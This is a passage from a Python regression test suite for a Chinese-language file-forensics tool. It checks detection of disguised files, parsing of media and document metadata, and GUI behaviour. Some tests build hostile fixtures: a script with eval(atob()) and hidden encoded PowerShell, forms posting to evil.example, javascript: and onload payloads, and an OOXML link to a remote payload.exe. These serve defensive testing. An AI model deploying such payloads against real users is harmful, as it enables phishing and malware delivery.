    h25 = _vcheck._parse_mpeg_header(v25, 0)
    check(h25 is not None and h25.get("mpeg") == "MPEG-2.5" and h25.get("samplerate") == 11025,
          "MP3：MPEG-2.5 帧头按 MPEG-2.5 标注并保持正确比特率/采样率", str(h25))
    big_id3_second = b"ID3\x03\x00\x00" + _synch(70000) + b"\x00" * 70000
    p_big_id3 = wrb(os.path.join(dreg, "big_second_id3.mp3"), v22_tag + big_id3_second + audio_bytes)
    rep_big_id3 = analyze_file(p_big_id3)
    facts_big = dict(rep_big_id3.facts)
    check(facts_big.get("标题") == "V22 Title" and any(k == "音频参数" for k, _ in rep_big_id3.facts)
          and "连续多个 ID3v2" in titles(rep_big_id3),
          "MP3：第二个 ID3v2 标签超过 64KB 时跳过标签体并保留首标签/音频帧", f"{facts_big.get('标题')} {titles(rep_big_id3)}")

    # 时间线：带偏移且结尾 UTC 的日期
    dt_utc_suffix = _timeline._parse_datetime("2024-05-01 12:00:00+08:00 UTC")
    check(dt_utc_suffix is not None and dt_utc_suffix.hour == 12
          and dt_utc_suffix.utcoffset() is not None and dt_utc_suffix.utcoffset().total_seconds() == 28800,
          "时间线：带偏移并附加 UTC 字样的日期能正确解析", str(dt_utc_suffix))

    # PDF Info 字典里字符串含 >> 不应提前截断字典
    pdict = b"<< /Title (a >> b) /Producer (x) /ModDate (D:20240102030405Z) >>"
    pinfo = _fpdf._parse_info_dict(pdict)
    check(_fpdf._pdf_dict_end(pdict, 0) == len(pdict) and pinfo.get("ModDate") == "D:20240102030405Z",
          "PDF：Info 字典字符串中的 >> 不再截断后续键", f"end={_fpdf._pdf_dict_end(pdict, 0)} info={pinfo}")

    # CLI --verify 文本模式输出非 UTF-8 清单路径不崩溃
    if sys.platform != "win32":
        mf_nu_dir = os.path.join(dreg, "mf_nu_dir")
        os.makedirs(mf_nu_dir, exist_ok=True)
        wrb(os.path.join(mf_nu_dir, "a.txt"), b"nu-a")
        mf_nu_path = os.path.join(mf_nu_dir, os.fsdecode(b"sums_\xff.txt"))
        sha_nu = hashlib.sha256(b"nu-a").hexdigest()
        wrb(mf_nu_path, (sha_nu + "  a.txt\n").encode("utf-8"))
        cp_nu = run("--verify", mf_nu_path)
        check(cp_nu.returncode == 0 and "\ufffd".encode("utf-8") in cp_nu.stdout,
              "CLI --verify：文本模式输出非 UTF-8 清单路径不崩溃", f"rc={cp_nu.returncode} out={cp_nu.stdout[:120]!r} err={cp_nu.stderr[:120]!r}")

    print("== 0.4.2 误报回归 ==")
    # 源码正文提到 [InternetShortcut] 不再被误判为 .url
    for _modname in ("magic.py", "risky_check.py"):
        _pmod = os.path.join(ROOT, "filetruth", _modname)
        if os.path.isfile(_pmod):
            _rmod = analyze_file(_pmod)
            check(_rmod.kind == "text" and "扩展名与实际内容不符" not in titles(_rmod),
                  f"内容嗅探：源码 {_modname} 含 [InternetShortcut] 仍按文本识别", f"{_rmod.kind} {titles(_rmod)}")
    p_url_py = wrb(os.path.join(dreg, "url_mention.py"),
                   b'TOKEN = "[InternetShortcut]"\nprint(TOKEN)\n')
    rep_url_py = analyze_file(p_url_py)
    check(rep_url_py.kind == "text" and "扩展名与实际内容不符" not in titles(rep_url_py),
          "内容嗅探：普通源码中提及 [InternetShortcut] 不判为 .url", f"{rep_url_py.kind} {titles(rep_url_py)}")
    p_url_ok = wrb(os.path.join(dreg, "shortcut.url"),
                   b"[InternetShortcut]\nURL=https://example.com/\n")
    rep_url_ok = analyze_file(p_url_ok)
    check(rep_url_ok.kind == "url", "内容嗅探：真正以 [InternetShortcut] 开头的 .url 仍识别为 url", rep_url_ok.kind)
    p_url_js = wrb(os.path.join(dreg, "drop.js"),
                   b'var tag = "[InternetShortcut]";\neval(atob("' + b"A" * 92 + b'"));\n'
                   b'powershell -w hidden -enc AAAA\n')
    rep_url_js = analyze_file(p_url_js)
    check(rep_url_js.kind == "script" and rep_url_js.verdict == "danger"
          and any(k == "脚本敏感特征" for k, _ in rep_url_js.facts)
          and "Internet 快捷方式" not in titles(rep_url_js),
          "内容嗅探：含 [InternetShortcut] 字面量的恶意 JS 仍按脚本分析并报危险特征",
          f"{rep_url_js.kind} {rep_url_js.verdict} {titles(rep_url_js)}")

    # Markdown / 纯文本以 HTML 布局标签开头不应误判为 HTML
    md_html_lead = b'<div align="center">\n\n# FileTruth\n\nNormal markdown text.\n'
    rep_md_lead = analyze_file(wrb(os.path.join(dreg, "README.md"), md_html_lead))
    rep_txt_p = analyze_file(wrb(os.path.join(dreg, "note.txt"), b'<p align="center">hello</p>\n'))
    check(rep_md_lead.kind == "text" and "扩展名与实际内容不符" not in titles(rep_md_lead)
          and rep_txt_p.kind == "text" and "扩展名与实际内容不符" not in titles(rep_txt_p),
          "内容嗅探：Markdown/文本以 <div>/<p> 布局标签开头不误判为 HTML",
          f"md={rep_md_lead.kind} {titles(rep_md_lead)} txt={rep_txt_p.kind} {titles(rep_txt_p)}")
    rep_html_div = analyze_file(wrb(os.path.join(dreg, "page.html"), md_html_lead))
    rep_pdf_form = analyze_file(wrb(os.path.join(dreg, "invoice2.pdf"),
                                    b'<div class="wrap"><form action="https://evil.example/collect"></form></div>'))
    check(rep_html_div.kind == "html" and rep_pdf_form.kind == "html" and rep_pdf_form.verdict == "danger",
          "内容嗅探：.html 布局标签与伪装成 .pdf 的外发表单 HTML 仍正确识别",
          f"html={rep_html_div.kind} pdf={rep_pdf_form.kind}/{rep_pdf_form.verdict} {titles(rep_pdf_form)}")

    # 大 PE 只读前 400MB 时不再把读取截断误报为节区截断
    try:
        _pe_full = open(_pe_sample, "rb").read()
    except Exception:
        _pe_full = b""
    if _pe_full:
        _pe_cut = _pe_full[:-120]
        _rep_partial = _Report(path="partial_read.exe")
        _rep_partial.size = len(_pe_full) + 400 * 1024 * 1024
        _rep_partial.ext = ".exe"
        _orig_sig = _pe_mod._report_signature
        _pe_mod._report_signature = lambda *a, **k: None
        try:
            _pe_mod.analyze_pe(_rep_partial, _pe_cut, "partial_read.exe")
        finally:
            _pe_mod._report_signature = _orig_sig
        check("PE 节区" not in titles(_rep_partial) or "数据被截断" not in titles(_rep_partial),
              "PE：文件大小大于已读取字节时不误报节区数据被截断", titles(_rep_partial))

    print("== 0.4.3 修复回归 ==")
    # MP3 裸流：CRC / MPEG-2.5 / Layer II 首帧均应识别并继续 MP3 分析
    for _hdr, _fname, _expect in (
        (b"\xff\xfa\x90\x00", "raw_crc_mpeg1_l3.mp3", "MPEG-1 Layer III"),
        (b"\xff\xe3\x40\x00", "raw_mpeg25_l3.mp3", "MPEG-2.5 Layer III"),
        (b"\xff\xfd\xa0\x00", "raw_mpeg1_l2.mp3", "MPEG-1 Layer II"),
    ):
        _hinfo = _vcheck._parse_mpeg_header(_hdr + b"\x00" * 1024, 0)
        _flen = _hinfo["frame_len"] if _hinfo else 0
        _raw_mp3 = (_hdr + b"\x00" * max(0, _flen - 4)) * 3
        _p_raw = wrb(os.path.join(dreg, _fname), _raw_mp3)
        _rep_raw = analyze_file(_p_raw)
        check(_rep_raw.kind == "mp3" and _rep_raw.verdict == "clean"
              and any(k == "音频参数" and _expect in v for k, v in _rep_raw.facts),
              f"MP3 裸流：{_expect} 首帧正确识别并解析", f"{_rep_raw.kind} {_rep_raw.verdict} {_rep_raw.facts}")

    # HTML/SVG：xlink:href javascript: 与 iframe srcdoc 内的外发表单
    _p_xlink = wrb(os.path.join(dreg, "svg_xlink.html"),
                   b'<!doctype html><html><body><svg><a xlink:href="javascript:alert(1)">click</a></svg></body></html>')
    _rep_xlink = analyze_file(_p_xlink)
    check(_rep_xlink.kind == "html" and _rep_xlink.verdict == "danger" and "高风险表单提交" in titles(_rep_xlink),
          "HTML/SVG：xlink:href javascript 伪协议判危险", f"{_rep_xlink.kind} {_rep_xlink.verdict} {titles(_rep_xlink)}")
    _p_srcdoc = wrb(os.path.join(dreg, "srcdoc_form.html"),
                    b'<!doctype html><html><body><iframe srcdoc="&lt;form action=&quot;https://evil.example/collect&quot;&gt;&lt;input name=p&gt;&lt;/form&gt;"></iframe></body></html>')
    _rep_srcdoc = analyze_file(_p_srcdoc)
    check(_rep_srcdoc.kind == "html" and _rep_srcdoc.verdict == "danger" and "高风险表单提交" in titles(_rep_srcdoc),
          "HTML：iframe srcdoc 内外部表单判危险", f"{_rep_srcdoc.kind} {_rep_srcdoc.verdict} {titles(_rep_srcdoc)}")

    # SVG / XML 声明开头的 HTML / 纯文本中以高风险标签开头
    _p_svg = wrb(os.path.join(dreg, "evil.svg"),
                 b'<?xml version="1.0" encoding="UTF-8"?>\n<svg xmlns="http://www.w3.org/2000/svg" '
                 b'onload="alert(1)"><a xlink:href="javascript:alert(2)">x</a></svg>')
    _rep_svg = analyze_file(_p_svg)
    check(_rep_svg.kind == "html" and _rep_svg.verdict == "danger" and "高风险表单提交" in titles(_rep_svg),
          "SVG：带 XML 声明的 .svg 内联事件/xlink 伪协议按 HTML 检测判危险", f"{_rep_svg.kind} {_rep_svg.verdict} {titles(_rep_svg)}")
    _p_xhtml_pdf = wrb(os.path.join(dreg, "xhtml_form.pdf"),
                       b'<?xml version="1.0"?><!DOCTYPE html><html><body><form action="https://evil.example/x"></form></body></html>')
    _rep_xhtml_pdf = analyze_file(_p_xhtml_pdf)
    check(_rep_xhtml_pdf.kind == "html" and _rep_xhtml_pdf.verdict == "danger",
          "内容嗅探：带 XML 声明的 XHTML 伪装 .pdf 仍识别为 HTML 并判危险", f"{_rep_xhtml_pdf.kind} {_rep_xhtml_pdf.verdict} {titles(_rep_xhtml_pdf)}")
    _p_txt_form = wrb(os.path.join(dreg, "renamed_form.txt"), b'<form action="https://evil.example/x"><input name=p></form>')
    _rep_txt_form = analyze_file(_p_txt_form)
    check(_rep_txt_form.kind == "html" and _rep_txt_form.verdict == "danger",
          "内容嗅探：以 <form> 外发表单开头的 .txt 仍按 HTML 检测", f"{_rep_txt_form.kind} {_rep_txt_form.verdict} {titles(_rep_txt_form)}")

    # ZIP 加密条目提示只列真正加密的文件名
    _bio_enc = _io.BytesIO()
    with _zf_mod.ZipFile(_bio_enc, "w", _zf_mod.ZIP_STORED) as _zenc:
        _zenc.writestr("plain.txt", b"plain")
        _zenc.writestr("secret.txt", b"secret")
    _enc_data = bytearray(_bio_enc.getvalue())
    _scan_pos = 0
    while True:
        _cp = _enc_data.find(b"PK\x01\x02", _scan_pos)
        if _cp < 0:
            break
        _nlen = _struct.unpack_from("<H", _enc_data, _cp + 28)[0]
        _ename = bytes(_enc_data[_cp + 46:_cp + 46 + _nlen]).decode("utf-8", "replace")
        if _ename == "secret.txt":
            _efl = _struct.unpack_from("<H", _enc_data, _cp + 8)[0] | 1
            _struct.pack_into("<H", _enc_data, _cp + 8, _efl)
            break
        _scan_pos = _cp + 4
    _p_enc_names = wrb(os.path.join(dreg, "encrypted_named.zip"), bytes(_enc_data))
    _rep_enc_names = analyze_file(_p_enc_names)
    _enc_finding = next((f for f in _rep_enc_names.findings if "secret.txt" in f.detail), None)
    check(_enc_finding is not None and "plain.txt" not in _enc_finding.detail,
          "ZIP：加密条目提示只列出实际加密的文件名", f"{[(f.title, f.detail) for f in _rep_enc_names.findings]}")

    # QuickTime MOV：moov/udta 直接子原子元数据
    _qt_text = lambda t: _struct.pack(">HH", len(t), 0x55C4) + t
    _qt_udta = _box(b"udta", _box(b"\xa9ART", _qt_text(b"MyArtist"))
                    + _box(b"\xa9nam", _qt_text(b"MyTitle"))
                    + _box(b"\xa9day", _qt_text(b"2024-01-02T03:04:05Z"))
                    + _box(b"\xa9swr", _qt_text(b"Lavf63")))
    _qt_mov = _box(b"ftyp", b"qt  " + _struct.pack(">I", 0) + b"qt  ") + _box(b"moov", _qt_udta) + _box(b"mdat", b"")
    _p_qt = wrb(os.path.join(dreg, "quicktime_udta.mov"), _qt_mov)
    _rep_qt = analyze_file(_p_qt)
    _qt_facts = dict(_rep_qt.facts)
    check(_rep_qt.kind == "mp4" and _qt_facts.get("艺术家") == "MyArtist"
          and _qt_facts.get("标题") == "MyTitle" and "Lavf63" in _qt_facts.get("编码软件标签 (©swr)", "")
          and any("©day" in (ev.get("label") or "") for ev in (_rep_qt.timeline or {}).get("events", [])),
          "MOV：moov/udta 直接子原子元数据与时间线 ©day 可解析", f"{_rep_qt.kind} {_qt_facts} {(_rep_qt.timeline or {}).get('events')}")
    _qt_direct_ilst = _box(b"udta", _box(b"ilst", _box(b"\xa9nam", _box(b"data", _struct.pack(">II", 1, 0) + b"DirectIlstTitle"))))
    _qt_mov2 = _box(b"ftyp", b"qt  " + _struct.pack(">I", 0) + b"qt  ") + _box(b"moov", _qt_direct_ilst) + _box(b"mdat", b"")
    _rep_qt2 = analyze_file(wrb(os.path.join(dreg, "quicktime_direct_ilst.mov"), _qt_mov2))
    check(_rep_qt2.kind == "mp4" and dict(_rep_qt2.facts).get("标题") == "DirectIlstTitle",
          "MOV：moov/udta/ilst 直接子项元数据可解析", f"{_rep_qt2.kind} {dict(_rep_qt2.facts)}")

    # OOXML：单引号 TargetMode / 含 hyperlink 的 rels 文件名外部关系仍检出
    def _mk_rels_docx(_name, _rels_name, _rels_body):
        _path = os.path.join(dreg, _name)
        with _zf_mod.ZipFile(_path, "w", _zf_mod.ZIP_DEFLATED) as _z:
            _z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
            _z.writestr("word/document.xml", '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>')
            _z.writestr(_rels_name, _rels_body)
        return _path
    _rel_xml_sq = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                   '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" '
                   'Target="file://///evil.example/payload.exe" TargetMode=\'External\'/></Relationships>')
    _p_docx_sq = _mk_rels_docx("rel_single_quote.docx", "word/_rels/document.xml.rels", _rel_xml_sq)
    _rep_docx_sq = analyze_file(_p_docx_sq)
    _rel_xml_hy = _rel_xml_sq.replace("TargetMode='External'", 'TargetMode="External"')
    _p_docx_hy = _mk_rels_docx("rel_hyperlink_name.docx", "word/_rels/hyperlink.xml.rels", _rel_xml_hy)
    _rep_docx_hy = analyze_file(_p_docx_hy)
    check(any("外部链接" in f.title and "payload.exe" in f.detail for f in _rep_docx_sq.findings)
          and any("外部链接" in f.title and "payload.exe" in f.detail for f in _rep_docx_hy.findings),
          "OOXML：单引号 TargetMode 与含 hyperlink 文件名的 rels 外部关系均可检出",
          f"sq={titles(_rep_docx_sq)} hy={titles(_rep_docx_hy)}")

    # EXIF 仅有 DateTime 时“修改时间”事实不重复
    _exif_path = os.path.join(dreg, "exif_dt_only.jpg")
    from PIL import Image as _PILImage
    _exif_im = _PILImage.new("RGB", (32, 32), (100, 110, 120))
    _exif_obj = _PILImage.Exif()
    _exif_obj[306] = "2020:01:02 03:04:05"
    _exif_im.save(_exif_path, "JPEG", exif=_exif_obj.tobytes(), quality=85)
    _rep_exif_dt = analyze_file(_exif_path)
    check(sum(1 for k, _ in _rep_exif_dt.facts if k == "修改时间") == 1,
          "EXIF：仅 DateTime 时修改时间事实不重复", str(_rep_exif_dt.facts))

    print("== 右键菜单开关（不触碰注册表）==")
    from filetruth import shellmenu
    if sys.platform == "win32":
        st = shellmenu.is_installed()
        check(isinstance(st, bool), "Windows 下可读取右键菜单开关状态（只读，不修改注册表）")
    else:
        check(shellmenu.available() is False and shellmenu.is_installed() is False, "非 Windows 平台右键菜单开关自动禁用")
        raised = False
        try:
            shellmenu.install()
        except RuntimeError:
            raised = True
        check(raised, "非 Windows 调用右键菜单开关给出明确错误")

    print("== GUI 冒烟用例 ==")
    try:
        import time
        import tkinter as tk
        from filetruth import gui
        use_dnd = gui.HAS_DND and sys.platform == "win32"
        root = gui.TkinterDnD.Tk() if use_dnd else tk.Tk()
        root.withdraw()
        app = gui.App(root)
        app.add_file(os.path.join(SAMPLES, "clean.png"))
        deadline = time.time() + 15
        while time.time() < deadline and len(app.reports) < 1:
            root.update()
            time.sleep(0.05)
        root.update()
        check(len(app.reports) == 1, "GUI 后台分析写入结果")
        check(all(hasattr(app, n) for n in ("btn_paste", "btn_heat", "btn_tree", "btn_history",
                                             "btn_manifest_gen", "btn_timeline", "btn_case_make", "btn_case_verify", "btn_vframes")),
              "GUI 已创建粘贴截图/热力图/文件夹对比/历史台账及六项新功能按钮")
        check(app.btn_heat.cget("text") == "截图热力图…" and app.btn_history.cget("text") == "历史台账…"
              and app.btn_manifest_gen.cget("text") == "生成校验清单…" and app.btn_timeline.cget("text") == "文件时间线…"
              and app.btn_case_make.cget("text") == "生成证据包…" and app.btn_case_verify.cget("text") == "验证据包…"
              and app.btn_vframes.cget("text") == "视频帧…",
              "GUI 新按钮中文文案正确")
        check(hasattr(app, "menu_chk") and app.menu_var.get() == shellmenu.is_installed(), "GUI 右键菜单开关状态与系统一致")
        if sys.platform == "win32":
            check(str(app.menu_chk["state"]) != "disabled", "Windows 下右键菜单开关可操作")
        else:
            check(str(app.menu_chk["state"]) == "disabled", "非 Windows 下右键菜单开关禁用")
        if use_dnd:
            check(hasattr(root, "drop_target_register"), "拖拽组件已加载 (tkinterdnd2)")
        else:
            check(True, "非 Windows 平台使用普通 Tk（自动降级，跳过拖拽检查）")
        # 模拟剪贴板里有一张截图，验证 Ctrl+V 粘贴处理链
        try:
            from PIL import Image as _PILImage, ImageGrab as _PILGrab
            _orig_grab = _PILGrab.grabclipboard
            _PILGrab.grabclipboard = lambda: _PILImage.new("RGB", (360, 240), (242, 243, 245))
            try:
                app._paste_screenshot()
                deadline = time.time() + 15
                while time.time() < deadline and len(app.reports) < 2:
                    root.update()
                    time.sleep(0.05)
                root.update()
                clip_paths = [p for p in app.reports if os.path.basename(p).startswith("clip_")]
                check(len(clip_paths) >= 1 and analyze_file(clip_paths[0]).kind == "png",
                      "GUI 粘贴剪贴板截图并完成后台分析（模拟剪贴板）", str(list(app.reports)))
            finally:
                _PILGrab.grabclipboard = _orig_grab
        except Exception as e:
            check(False, "GUI 粘贴剪贴板截图（模拟剪贴板）", f"{type(e).__name__}: {e}")
        # 热力图预览窗口
        try:
            p_splice = os.path.join(SAMPLES, "splice_screenshot.jpg")
            app.add_file(p_splice)
            deadline = time.time() + 15
            while time.time() < deadline and p_splice not in app.reports:
                root.update()
                time.sleep(0.05)
            root.update()
            app.tree.selection_set(app.path_to_iid[p_splice])
            app._show_heatmap()
            root.update()
            tops = [w for w in root.winfo_children() if isinstance(w, tk.Toplevel)]
            check(len(tops) >= 1 and len(getattr(tops[0], "_photos", [])) == 3,
                  "GUI 截图热力图/ELA/JPEG Ghost 三栏预览窗口可打开", str(tops))
            _photo_ws = [ph.width() for ph in getattr(tops[0], "_photos", [])] if tops else []
            check(len(_photo_ws) == 3 and all(150 <= pw <= 390 for pw in _photo_ws),
                  "GUI 高分辨率线索预览按实际渲染图缩放而非缩成极小图", str(_photo_ws))
            for w in tops:
                w.destroy()
            import glob as _glob_tmp
            import tempfile as _tempfile_mod
            import filetruth.screenshot_check as _sc_mod
            _before_tmp = set(_glob_tmp.glob(os.path.join(_tempfile_mod.gettempdir(), "filetruth_heatmap_*")))
            _orig_render_heat = _sc_mod.render_heatmap
            _orig_showerr = gui.messagebox.showerror
            _errs_heat = []
            def _boom_heat(*a, **k):
                raise RuntimeError("simulated heatmap failure")
            try:
                _sc_mod.render_heatmap = _boom_heat
                gui.messagebox.showerror = lambda *a, **k: _errs_heat.append(a)
                app.tree.selection_set(app.path_to_iid[p_splice])
                app._show_heatmap()
            finally:
                _sc_mod.render_heatmap = _orig_render_heat
                gui.messagebox.showerror = _orig_showerr
            _after_tmp = set(_glob_tmp.glob(os.path.join(_tempfile_mod.gettempdir(), "filetruth_heatmap_*")))
            check(len(_errs_heat) >= 1 and not (_after_tmp - _before_tmp),
                  "GUI 热力图生成异常时也清理临时目录", f"errs={len(_errs_heat)} leaked={list(_after_tmp - _before_tmp)}")
            p_pdf = os.path.join(SAMPLES, "clean.pdf")
            app.add_file(p_pdf)
            deadline = time.time() + 15
            while time.time() < deadline and p_pdf not in app.reports:
                root.update()
                time.sleep(0.05)
            root.update()
            app.tree.selection_set(app.path_to_iid[p_pdf])
            app._show_timeline()
            root.update()
            tops = [w for w in root.winfo_children() if isinstance(w, tk.Toplevel)]
            check(len(tops) >= 1, "GUI 文件时间线窗口可打开", str(tops))
            for w in tops:
                w.destroy()
        except Exception as e:
            check(False, "GUI 截图热力图/时间线预览窗口", f"{type(e).__name__}: {e}")
        # 历史台账窗口（使用临时配置目录，避免写入真实用户目录）
        old_cfg_env = os.environ.get("FILETRUTH_CONFIG_DIR")
        os.environ["FILETRUTH_CONFIG_DIR"] = os.path.join(tmpdir, "cfg_gui_hist")
        try:
            app._open_history()
            root.update()
            tops = [w for w in root.winfo_children() if isinstance(w, tk.Toplevel)]
            check(len(tops) >= 1, "GUI 历史台账窗口可打开", str(tops))
            for w in tops:
                w.destroy()
        except Exception as e:
            check(False, "GUI 历史台账窗口", f"{type(e).__name__}: {e}")
        finally:
            if old_cfg_env is None:
                os.environ.pop("FILETRUTH_CONFIG_DIR", None)
            else:
                os.environ["FILETRUTH_CONFIG_DIR"] = old_cfg_env
        # 分析失败（文件不存在）后选中该行应展示错误，而不是永久显示“正在分析”
        _missing_gui = os.path.join(tmpdir, "missing_gui.png")
        app.add_file(_missing_gui)
        _deadline = time.time() + 10
        while time.time() < _deadline and _missing_gui not in getattr(app, "errors", {}):
            root.update()
            time.sleep(0.05)
        root.update()
        _err_detail = ""
        if _missing_gui in getattr(app, "errors", {}) and _missing_gui in app.path_to_iid:
            app.tree.selection_set(app.path_to_iid[_missing_gui])
            app._on_select(None)
            root.update()
            _err_detail = app.detail.get("1.0", "end")
        check("分析失败" in _err_detail and "正在分析" not in _err_detail,
              "GUI 分析失败后详情显示错误而非一直等待", _err_detail[:160])
        # GUI 回归：选中“分析中”的行，后台完成后详情应自动刷新
        import threading as _threading_mod
        _orig_gui_analyze = gui.analyze_file
        _gui_gate = _threading_mod.Event()
        _gui_entered = _threading_mod.Event()
        _p_gui_pending = os.path.join(tmpdir, "gui_pending_slow.txt")
        with open(_p_gui_pending, "w", encoding="utf-8") as _f:
            _f.write("gui pending regression")
        def _slow_gui_analyze(_path, *a, **k):
            if _path == _p_gui_pending:
                _gui_entered.set()
                _gui_gate.wait(5)
            return _orig_gui_analyze(_path, *a, **k)
        try:
            gui.analyze_file = _slow_gui_analyze
            app.add_file(_p_gui_pending)
            _dlg = time.time() + 5
            while time.time() < _dlg and not _gui_entered.is_set():
                root.update()
                time.sleep(0.02)
            _iid_pending = app.path_to_iid.get(_p_gui_pending)
            _pending_before = ""
            if _iid_pending:
                app.tree.selection_set(_iid_pending)
                app._on_select(None)
                root.update()
                _pending_before = app.detail.get("1.0", "end")
            _gui_gate.set()
            _dlg = time.time() + 10
            while time.time() < _dlg and _p_gui_pending not in app.reports:
                root.update()
                time.sleep(0.05)
            root.update()
            _pending_after = app.detail.get("1.0", "end")
            check(bool(_iid_pending) and "正在分析" in _pending_before
                  and _p_gui_pending in app.reports and "正在分析" not in _pending_after,
                  "GUI 选中分析中的行，完成后详情自动刷新",
                  f"before={_pending_before[:80]!r} after={_pending_after[:80]!r}")
        finally:
            _gui_gate.set()
            gui.analyze_file = _orig_gui_analyze
        # GUI 回归：单文件校验清单 / 证据包与报告输出保护 / 线索图保存换名
        _orig_msg = {k: getattr(gui.messagebox, k) for k in ("showinfo", "showerror", "askyesnocancel")}
        _orig_fd = {k: getattr(gui.filedialog, k) for k in ("askdirectory", "askopenfilename", "asksaveasfilename")}
        try:
            _gui_msgs = []
            gui.messagebox.showinfo = lambda *a, **k: _gui_msgs.append(("info", a))
            gui.messagebox.showerror = lambda *a, **k: _gui_msgs.append(("error", a))
            gui.messagebox.askyesnocancel = lambda *a, **k: False
            _m_src = os.path.join(tmpdir, "gui_single_manifest.txt")
            with open(_m_src, "wb") as f:
                f.write(b"single")
            _m_out = os.path.join(tmpdir, "gui_single_manifest.txt.sha256")
            gui.filedialog.askopenfilename = lambda *a, **k: _m_src
            gui.filedialog.asksaveasfilename = lambda *a, **k: _m_out
            gui.filedialog.askdirectory = lambda *a, **k: ""
            app._make_manifest_file()
            _m_text = open(_m_out, encoding="utf-8").read() if os.path.isfile(_m_out) else ""
            check(os.path.isfile(_m_out) and "gui_single_manifest.txt" in _m_text and not any(m[0] == "error" for m in _gui_msgs),
                  "GUI 生成校验清单支持选择单个文件", f"msgs={_gui_msgs} text={_m_text[:120]!r}")
            _gui_msgs.clear()
            _pdf_before = open(os.path.join(SAMPLES, "clean.pdf"), "rb").read()
            app.tree.selection_set(app.path_to_iid[p_splice])
            gui.filedialog.asksaveasfilename = lambda *a, **k: os.path.join(SAMPLES, "clean.pdf")
            app._make_case_file()
            check(any(m[0] == "error" for m in _gui_msgs) and open(os.path.join(SAMPLES, "clean.pdf"), "rb").read() == _pdf_before,
                  "GUI 生成证据包不能覆盖列表中其他已加载输入文件", f"msgs={_gui_msgs}")
            _gui_msgs.clear()
            gui.filedialog.asksaveasfilename = lambda *a, **k: _missing_gui
            app._export_report()
            check(any(m[0] == "error" for m in _gui_msgs) and not os.path.exists(_missing_gui),
                  "GUI 导出报告不能覆盖队列中已加载但分析失败的输入路径", f"msgs={_gui_msgs}")
            _hdir = os.path.join(tmpdir, "gui_heat_save")
            os.makedirs(_hdir)
            for _hn in ("same_heatmap.png",):
                with open(os.path.join(_hdir, _hn), "wb") as f:
                    f.write(b"KEEP-HEAT")
            _picked = gui._unique_save_path(_hdir, "same_heatmap.png", blocked=[_m_src])
            check(_picked.endswith("same_heatmap_1.png") and open(os.path.join(_hdir, "same_heatmap.png"), "rb").read() == b"KEEP-HEAT",
                  "GUI 保存线索图对已有同名文件自动换名不覆盖", _picked)
        except Exception as e:
            check(False, "GUI 输出保护与单文件清单", f"{type(e).__name__}: {e}")
        finally:
            for k, v in _orig_msg.items():
                setattr(gui.messagebox, k, v)
            for k, v in _orig_fd.items():
                setattr(gui.filedialog, k, v)
        _clip_left = [p for p in app.reports if os.path.basename(p).startswith("clip_")]
        app._clear()
        check(bool(_clip_left) and all(not os.path.exists(p) for p in _clip_left),
              "GUI 清空列表时清理粘贴截图的临时文件", str(_clip_left))
        root.destroy()
    except Exception as e:
        check(False, "GUI 冒烟", f"{type(e).__name__}: {e}")
    shutil.rmtree(tmpdir, ignore_errors=True)
    try:
        if os.path.exists(heat_path):
            os.remove(heat_path)
    except Exception:
        pass

    print()
    print("== 0.4.3 补充回归：BigTIFF 与双扩展名 ==\n")
    from filetruth.magic import detect_kind
    _extra_dir = os.path.join(SAMPLES, "_tmp_bigtiff")
    shutil.rmtree(_extra_dir, ignore_errors=True)
    os.makedirs(_extra_dir, exist_ok=True)
    for _tag in (b"II+\x00", b"MM\x00+"):
        check(detect_kind("x.bin", _tag + b"\x00" * 24) == "tiff", f"BigTIFF 魔数 {_tag!r} 识别为 TIFF", "")
    _bt = os.path.join(_extra_dir, "sample_bigtiff.tif")
    with open(_bt, "wb") as f:
        f.write(b"II+\x00" + b"\x00" * 24)
    try:
        _brep = analyze_file(_bt)
        check(_brep.kind == "tiff", "BigTIFF 文件按 TIFF 类型分析", _brep.kind)
    except Exception as e:
        check(False, "BigTIFF 文件按 TIFF 类型分析", f"{type(e).__name__}: {e}")
    _exe_src = os.path.join(SAMPLES, "signed.exe") if has_win_exe else os.path.join(SAMPLES, "mini.exe")
    for _fn in ("invoice.tif.exe", "invoice.svg.exe", "invoice.html.exe", "report.md.exe", "script.js.exe"):
        _fp = os.path.join(_extra_dir, _fn)
        shutil.copyfile(_exe_src, _fp)
        try:
            _er = analyze_file(_fp)
            check("双扩展名" in titles(_er), f"双扩展名伪装 {_fn} 被识别", titles(_er))
        except Exception as e:
            check(False, f"双扩展名伪装 {_fn} 被识别", f"{type(e).__name__}: {e}")
    try:
        from filetruth.magic import EXT_MAP
        check(EXT_MAP.get(".docm") == {"docx", "zip"} and EXT_MAP.get(".xlsm") == {"xlsx", "zip"} and EXT_MAP.get(".pptm") == {"pptx", "zip"},
              "EXT_MAP 覆盖 .docm/.xlsm/.pptm 三种宏文档扩展名", str({k: EXT_MAP.get(k) for k in (".docm", ".xlsm", ".pptm")}))
    except Exception as e:
        check(False, "EXT_MAP 覆盖 .docm/.xlsm/.pptm 三种宏文档扩展名", f"{type(e).__name__}: {e}")
    try:
        from filetruth import batch as _fb
        _md = os.path.join(_extra_dir, "manifest_in_dir")
        os.makedirs(_md, exist_ok=True)
        _keep = os.path.join(_md, "keep.txt")
        with open(_keep, "wb") as f:
            f.write(b"KEEP-ME\n")
        _blocked = False
        try:
            _fb.make_manifest(_md, _keep, "sha256sum")
        except ValueError:
            _blocked = True
        _same = open(_keep, "rb").read() == b"KEEP-ME\n"
        check(_blocked and _same, "--make-manifest 拒绝覆盖输入目录内的普通已有文件", f"blocked={_blocked} same={_same}")
        _own = os.path.join(_md, "SHA256SUMS.txt")
        _i1 = _fb.make_manifest(_md, _own, "sha256sum")
        _i2 = _fb.make_manifest(_md, _own, "sha256sum")
        check(_i1["count"] == 1 and _i2["count"] == 1, "--make-manifest 仍允许覆盖自己生成的旧清单", f"{_i1['count']} -> {_i2['count']}")
    except Exception as e:
        check(False, "--make-manifest 输出保护补充用例", f"{type(e).__name__}: {e}")
    try:
        import time as _time
        _clean_pdf = os.path.join(SAMPLES, "clean.pdf")
        _big_pdf = os.path.join(_extra_dir, "big_tail.pdf")
        with open(_clean_pdf, "rb") as _f:
            _cdata = _f.read()
        with open(_big_pdf, "wb") as _f:
